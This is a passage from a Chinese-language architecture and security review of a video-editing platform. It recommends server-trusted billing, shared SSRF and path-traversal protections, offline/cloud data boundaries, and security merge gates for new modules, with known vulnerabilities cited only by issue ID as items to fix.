2. **计费真相原则（Single Source of Truth for Billing）**：
   - 服务端计费引擎只认 **服务端通道元数据（`ScopeSystem` vs `ScopeUser`）**，永不信任请求体中的 `byok: true` 或全局开关。
   - 建立“**无真实算力消耗 = 0 扣费**”红线，并强制所有异步耗时任务（影策生视频、831 批生视频、FFmpeg 去字幕）遵守“预冻结 -> 真实产出核验 -> 实结 / 失败 100% 原子退分”。
3. **统一安全 I/O 套件**：提供全项目复用的 `safehttp.NewSSRFProtectedClient()`（封禁私网/元数据/危险重定向）、`safepath.ResolveInside(root, rel)`（全站统一防穿越）与 `safefs.StreamUpload()`（限流落盘 + 自动清理 Multipart 临时文件）。

### 3.4 离线单机模式 vs 云端团队模式的无缝协同
1. **明确双模边界**：明确区分「个人资产（本机沙箱、个人备忘、个人主题偏好）」与「团队共享资产（审片会话视频、剪映共享草稿库、费用台账、831 共享剧库、协作画布）」。云端模式下团队共享资产一律存入租户/项目级共享区，杜绝“会话共享但文件私有导致 404”。
2. **双内核桥接同步**：桌面客户端连接云端时，本机微内核仍在 `127.0.0.1` 运行。可充分利用这一天然架构优势：重型本机任务（读取本地盘剪映草稿、本地 FFmpeg 高速转码、本地文件夹扫描、本地洛雪/PS 联动）由本机微内核执行，元数据与成片交接成果一键同步至云端服务器，真正实现 **“本机满血算力 + 云端团队协作”**。

### 3.5 与并发演进模块（M14–M18）的无缝衔接与防踩坑建议
工作区当前正在并发落地 `internal/entitlement`、`internal/runtimehub`、`internal/siteadmin`、`internal/skillhub` 及前端 `m12_boot_cat.js` 等新模块，建议总控在合入验收阶段强制过以下 **5 条安全与架构门禁**：
1. **M14/M15（`entitlement` 商业权益 / 会员体系升级）**：切勿沿用旧 `membership.Engine` 的全局 `BYOKEnabled` 零扣费逻辑与客户端 `byok: true` 信任模式；离线租约公钥必须编译固化且绑定硬件机器码与单调高水位时钟；生产构建严格剔除硬编码演示卡密/体验码。
2. **M16（`runtimehub` 运行库中心与启动猫 `m12_boot_cat.js`）**：正是解决本文 **P2-02（无 FFmpeg/PS/VoxCPM 降级透明化）** 与 **P2-11（一键开箱自检）** 的最佳承接点！建议让剪辑/音频/封面/去字幕等全部工具统一查询 `runtimehub` 能力状态，并由 `runtimehub` 接管异步 FFmpeg 任务队列（解决 P2-13）。同时注意将 `m12_boot_cat.js` 正确挂入 `index.html` 且清理动画定时器。
3. **M17（`siteadmin` 站点管理后台）**：接管 `overseas-ranking/reset-demo`、费用台账写删、系统公告、NAS 配置、用户/授权管理时统一经 `requireAdmin` + 操作审计日志 + 二次确认，并同步修复 P0-10（取消首注册自动给 Admin、无锁 PBKDF2 与登录限流）。
4. **M18（`skillhub` AI 技能中心）**：所有外部模型/Skill HTTP 回调与下载均强制走 `safehttp.NewSSRFProtectedClient()`（防 P0-07 SSRF），产出媒体文件统一带 `nosniff` + 禁止同源渲染 `.svg`（防 P0-08 XSS），并接入真实 LLM 替代打戏提示词/BGM/AI 漫剧/Codex 的纯规则模板（根治 P0-13）。
5. **全仓 CI 强制护栏**：合入主干前除 `go test ./...` 外，务必新增 `go test -race ./...`（直接拦截 P0-14 与 P1-09 并发竞态）及前端 API 契约自动化校验测试（拦截字段名拼写与 URL 漂移）。
